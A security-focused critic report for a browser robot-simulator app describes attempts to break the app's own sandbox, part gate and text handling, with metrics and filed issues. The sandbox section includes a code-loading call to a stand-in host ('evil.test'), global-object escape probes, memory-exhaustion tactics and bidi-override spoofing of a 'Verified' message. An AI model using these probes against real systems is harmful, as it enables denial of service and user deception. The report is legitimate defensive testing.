# Critic report

This is the principal critic's living report. It covers product judgment, deep security work, novelty and usefulness, one layer above QA (`docs/qa/REPORT.md`). It is rewritten on every run.

**This run:** 2026-11-21, 14 PT · `main` at `5f9f025` · focus **B: attack the system** (fourth B run).

No app code has changed on `main` since this morning's A run. Since the last *B* run (`9a06060`), two changes landed: remix keeps the brain (#72) and the follow camera (#73).

Earlier B runs covered the decoder, zip and ingredient gates, `import()` escapes, OPFS, CSP, the markup sweep and forging "verified". So this run went after what was left:
- memory and Pyodide's own loaders inside the program sandbox
- "sleeper" parts that might pass the ingredient drop test and blow up later
- storage abuse
- how far link-supplied *text* reaches
- stress on the new follow camera
- licenses

## Threat model (short)

A link is the whole attack surface. It carries a robot spec, a program (JS, Python or Blocks), a brain reference plus claim, and references to shared parts. Opening it costs no tap; running its program or brain costs one.

What an attacker wants:
1. Code or network access off the page: tracking, or fetching more code.
2. A fake "verified" or official-looking text.
3. Killing or freezing the receiver's tab, which matters most on a cheap phone.
4. Filling their storage.
5. Poisoning what gets remixed onward.

Boundaries: the CSP plus sandboxed blob workers (1), the share decoder and the gates (2), the watchdog (3), and user-only writes to IndexedDB (4).

## Scores

| Dimension | Score | Trend | Evidence (this run) |
|---|---|---|---|
| Novelty | 7 | → | No product change. The moat is still "a result you can check on your own phone". |
| Quality | 6 | → | #78 is still open. Stress held: 60 environment swaps while driving left the JS heap flat at 10 MB and renderer memory leveled off at 220 MB. The follow camera stays on and there are no errors. |
| Usefulness | 7 | → | No product change. |
| Accessibility | 6 | → | Not re-tested in depth (focus B). Metrics hold. #79, #45, #26 and #65 are open; #82 is a fix for #65 under review. |
| Security | 6 | → | Held: 0 off-origin requests across 16 new JS routes and 10 Python routes, sleeper parts refused, no storage writes from links. New: no memory budget for programs (#84, medium), bidi spoofing in names (#85, low), and #70 widened to a 900,000-character banner from a 1.4 KB link. These are medium and low, with no escape, so the score holds. |

## Metrics (390×844 touch, 4× CPU throttle, SwiftShader, built site via `vite preview`)

| Date | SHA | Interactive | First robot moving | Taps to moving | Transfer (JS / WASM / other) | RTF over 20 s driving | fps |
|---|---|---|---|---|---|---|---|
| 2026-11-21 (B, 14 PT) | 5f9f025 | 1.78 s‡ | 3.64 s‡ | 2 | 0.24 / 10.93 / 0.01 MB (#27) | 0.96–0.97¶ | 25–34 (lite mode) |
| 2026-11-21 (A, 06 PT) | 5f9f025 | 2.15 s‡ | 4.20 s‡ | 2 | 0.24 / 10.93 / 0.01 MB (#27) | 1.00 (program driving: 0.72–0.75, #80) | 19–30 (lite mode) |
| 2026-11-20 (C, 22 PT) | 6e7336e | 1.98 s‡ | 3.98 s‡ | 2 | 0.24 / 10.93 / 0.01 MB (#27) | 1.00 | 22–29 (lite mode) |
| 2026-11-20 (B, 14 PT) | 9a06060 | 2.6 s§ | 5.1 s§ | 2 | 0.24 / 10.93 / 0.01 MB (#27) | 0.99–1.01 | 14–21 (lite mode) |
| 2026-11-20 (A, 06 PT) | ca1aa45 | 1.7 s‡ | 3.9 s‡ | 2 | 0.24 / 10.93 / 0.01 MB (#27) | 0.95–1.01 | 25–34 (lite mode) |
| 2026-11-19 (C, 22 PT) | 7a51330 | 1.4 s‡ | 3.1 s‡ | 2 | 0.23 / 10.93 / 0.01 MB | 1.00 | 26–35 (lite mode) |
| 2026-11-19 (B) | 1e4023e | 2.1 s‡ | 3.9 s‡ | 2 | 0.23 / 10.93 / 0.01 MB | 1.00 | 23–35 (lite mode) |
| 2026-11-19 (A) | fa7c390 | 2.1 s† | 4.0 s | 2 | 0.22 / 10.93 / 0.01 MB | 1.00 | 22–28 (lite mode) |
| 2026-11-18 (C) | 1a33497 | 1.9 s | 3.3 s | 2 | 0.22 / 10.93 / 0.01 MB | 1.00 | 32–38 (lite mode) |
| 2026-11-18 (B) | 9ce70aa | 1.5 s | 3.1 s | 2 | 0.22 / 10.93 / 0.01 MB | 1.00 | 25–36 (lite mode) |

†Median of 3 runs.
‡Median of 3 runs. "Moving" means the rover moved more than 1 cm after tap 2 ("Drive a robot" → Scout). This run's runs: 1.78, 1.93, 1.73 s and 3.64, 3.67, 3.26 s.
§Median of 3 on a slower container. Not a regression.
¶This run's script was rewritten. It computes RTF from wall time across 20 hook calls, one per second, under throttle, which reads a little lower than the HUD's own RTF. Treat it as unchanged, not a regression.

Third-party requests on load: none (only `localhost:4173`). `npm audit`: 0 vulnerabilities. Production licenses are all permissive: 30 MIT, 3 Apache-2.0, 4 BSD, ISC, CC0, BlueOak, MIT-0, plus MPL-2.0 for Pyodide, which is used unmodified.

## Top 3 changes now (ranked by impact on the mission)

1. **Give programs a budget, not just a deny-list (#84, with #34 and #33).** The network boundary is solid. What a link's program can still do is *exhaust* the receiver's phone.
   - Measured: 1 MB per tick grows the tab by about 50 MB/s while RTF reads 1.00 and nothing looks wrong. 64 MB per tick reached 12.8 GB in 13 s on this container.
   - Workers can't read their own heap, so the budget has to live inside the worker.
   - *Short term:* count typed-array and ArrayBuffer bytes in `blockWorkerApis`, and check Pyodide's `HEAP8.length` after each tick.
   - *Better, and worth one spike:* run JS programs in a WebAssembly interpreter such as QuickJS. It gives a memory cap, an interrupt for runaway loops, no host APIs to deny-list, and the same `Math.*` on every device. That last point is what "claims for programs" (C run, top change 2) needs. One change closes three security issues and unlocks the newcomer share moment.
2. **One rule for link-supplied text: never quote it, always isolate it (#70, #85, #53).** A 382-character link can make our *error* banner say "✓ Verified on this device by Paya Sim". A 1.4 KB link puts 900,000 characters on screen. A U+202E in a name reverses our own sentence in the Remix bar.
   - These are separate bugs with one cause: link text gets written into our own sentences.
   - *Better:*
     - error messages name the field, not its value;
     - every link-supplied string renders through one helper that cuts it to length and wraps it in `<bdi>`;
     - names refuse bidi controls;
     - a unit test feeds a 10,000-character string to every decoder error path and checks the message stays short.
   - Do this before A6's "verified" badge is the thing people learn to trust.
3. **Make every curated recipe provably work, then make finishing one a moment (carried over, #78).** It is still the biggest gap for a newcomer. Owner upload for the line-follow brain is also still pending, and so is the 2-minute iPhone run of "Check it on this device".

## Deep dive: attacking the sandbox, the gates and the text

**Program sandbox: network holds, memory doesn't.**
- *JavaScript.* From a link program (Remix bar → Run its program):
  - `Worker`, `fetch` on every prototype and via `Function('return this')()` are all `undefined`;
  - a CSS-module `import()` is refused;
  - `MessageChannel` works but can't reach the page.
- *Python.* `pyodide_js.loadPackage("https://evil.test/…whl")` resolves with nothing loaded. `pyfetch` fails, and so do `open_url`, `urllib` and `socket` ("Host is unreachable"). `micropip` isn't shipped.
- Every request leaving `localhost:4173` was routed and recorded: **0**.
- Still reachable, and known (#33): `navigator.storage`, `navigator.locks`, and Python `os.listdir("/")`, which only lists Pyodide's in-memory filesystem.
- *Memory* is the gap (#84, above). The 64 MB-per-tick variant ended in `RangeError` and the page recovered, but only after 12.8 GB. A phone won't get that far.

**Ingredient gate: sleeper parts don't get through.**
- I built three MJCF parts meant to pass the drop test and explode once mounted: a 10 mg arm on a yaw hinge, a slide joint, and a tiny-inertia arm, all at the 1e6 stiffness cap. `npm run ingredient -- check` refused all three as "blew up in the physics test".
- An explicit spring past its stability limit grows from rounding noise alone, so a vertical drop that never excites the joint still catches it.
- The 1e6 number cap (`src/robot/ingredient.ts:502`) and the whitelist hold. #54 (mounted parts spawning through the floor) is the remaining physics hole.

**Storage.** Links never write to IndexedDB. Only a person's own import does, and imports are capped at 50 parts × 2 MB (`src/ui/myIngredientsModel.ts:13,79`). No quota abuse is possible from a link.

**Text from links (#70 widened, #85 new).**
- The decoder quotes `env`, `scene`, part ids, sensor ids and even the spec `version` into its errors, with no length limit.
- Markup stays inert, as in every earlier sweep. This is a spoofing problem, not code execution.
- Screenshots this run:
  - a fake "✓ Verified on this device by Paya Sim" inside the red banner;
  - a banner that runs off the bottom of the phone screen;
  - the Remix bar's sentence reversed by a bidi override.

**Stress on the follow camera (#73).**
- 60 environment swaps while driving: the JS heap stayed at 10 MB after a forced GC, and renderer memory went 180 → 220 MB and stopped there. Follow stays on, there are no page errors, and RTF is 1.00.
- Earlier runs found no WASM handle leaks, and the new `trackRobot()` adds none.

**What better looks like.** The security posture is now "nothing gets out". The next layer is "nothing gets used up, and nothing speaks in our voice". Both are cheap compared with what has already been built, and both protect the moment A6 depends on: a stranger's link, opened on a cheap phone, that the receiver can trust.

## Log (newest first, last 21 runs)

- 2026-11-21 14 PT (B, `5f9f025`): fourth security run, on what earlier runs hadn't covered. The program sandbox kept the network shut against 26 new JS and Python routes, sleeper parts were refused, and links can't write storage. Filed #84 (no memory budget for programs: about 50 MB/s, unnoticed) and #85 (bidi override in names reverses our text). Added evidence on #70: unbounded link values in error banners, 900k characters from 1.4 KB. Follow camera stress-clean. Scores flat.
- 2026-11-21 06 PT (A, `5f9f025`): fourth newcomer run, on the no-link journey through Offerings. The gallery is good; the hand-off isn't. Filed #78 (the maze Offering's program always ends in "Time's up!"), #79 (Offerings open as "Remixed from…", the title is lost, keyboard focus drops to body) and #80 (programs run at 0.72–0.75 RTF at 4× throttle). The line Offering laps in 28.2 s with 3 taps; success has no share moment. Quality 7→6.
- 2026-11-20 22 PT (C, `6e7336e`): third product/architecture run. mjswan narrows the "brain in a browser" novelty; checking on your own device is now the whole moat. A7 is feasible on physics (humanoid 10.6 ms per sim-second vs rover 23.8) but blocked on format. Filed #75 (no command or gait-clock input, no walking score). Proposed claims for programs. 0 of 5 Offerings are checkable (owner upload). #25 confirmed fixed. Scores flat.
- 2026-11-20 14 PT (B, `9a06060`): third security run, on the new A6/A8/A9 surfaces. Could not forge a "verified". CSP, the markup sweep, the gates and memory all hold. Filed #69 (a brain's body fingerprint ignores mounted parts, so it drives a modified rover and the check blames the brain) and #70 (a shared part's field names appear in our error banner). #33 was closed with no fix and still reproduces (owner's call). Scores flat.
- 2026-11-20 06 PT (A, `ca1aa45`): third newcomer run, on the exit-test path. The link → verified flow works in 1 tap and 2.1 s (4× throttle), and the remix keeps the brain and claim. Filed #64 (after "verified" the number vanishes and two places say "not checked") and #65 (phones never see the scene hint; the Reaching arm has no instruction). Novelty 6→7, usefulness 6→7, accessibility 7→6.
- 2026-11-19 22 PT (C, `7a51330`): second product/architecture run. "Watch it drive itself" works: brain driving 1.0 s after the tap, lap in 12.2 s, RTF 1.00. MuJoCo WASM has no SIMD (good for Safari exactness), but Safari has never been measured; proposed a `?check` page. Filed #60 (replay fetches from any host without naming it) and #61 (raw claimed score, no unit, mismatches the watched lap). Top risks: `main.ts` driver tangle, A7 policy fit. Usefulness 5→6.
- 2026-11-19 14 PT (B, `1e4023e`): second security run. #32 fix holds against every off-origin route in JS and Python. #33 still reproduces (OPFS, Locks, device APIs). Filed #53 (Details shows link claims as checked facts, before A6) and #54 (mounted parts spawn through the floor; up to a 15 m launch). No WASM or heap leaks under stress. Security 5→6.
- 2026-11-19 06 PT (A, `fa7c390`): second newcomer run. Card editor: polished, but made parts are a dead end and the defaults are wrong for wheels. The challenge has no hint and no success moment. Screen readers get nothing from the 3D view (#45). The editor in landscape hides Add (#46). Scores flat.
- 2026-11-18 22 PT (C, `1a33497`): first product/architecture run. The moat is serverless checkable results; the plan builds it but doesn't give results a use (make A6 a challenge). Claims don't version the parts or worlds (#41). Inline small policies. #32 is still open while the lane moved on. Scores flat.
- 2026-11-18 14 PT (B, `9ce70aa`): first security run. Decoder, zip and ingredient gates hold. Program worker escapes via `import()` (#32 high) and OPFS (#33). Watchdog slow-crawl (#34); silent Open-file freezes (#35). Security 6→5.
- 2026-11-18 06 PT (A, `a07d2e1`): first run, baseline scores. Newcomer journeys all work; robot leaves the view (#25), px type (#26), uncompressed WASM (#27). Top idea: make success a share moment.
